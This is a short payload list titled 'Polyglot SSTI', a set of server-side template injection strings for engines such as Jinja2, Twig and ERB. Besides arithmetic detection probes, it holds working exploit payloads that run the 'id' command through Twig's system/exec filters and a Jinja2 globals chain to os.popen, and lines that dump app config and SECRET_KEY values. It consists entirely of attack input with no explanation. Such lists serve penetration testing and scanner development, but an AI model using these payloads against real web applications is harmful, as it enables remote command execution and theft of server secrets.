# Polyglot SSTI

${{<%[%'"}}%\

{{7*'7'}}
a]{{7*7}}[a
{{self}}
${7*7}
<%= 7*7 %>
#{7*7}
{{dump(app)}}
{{app.request.server.all|join(',')}}
{{['id']|filter('system')}}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{config.items()}}
{{settings.SECRET_KEY}}
{{request.application.__self__._get_data_for_json.__globals__['json'].JSONEncoder.default.__init__.__globals__['os'].popen('id').read()}}

POLYGLOTMARKER8172
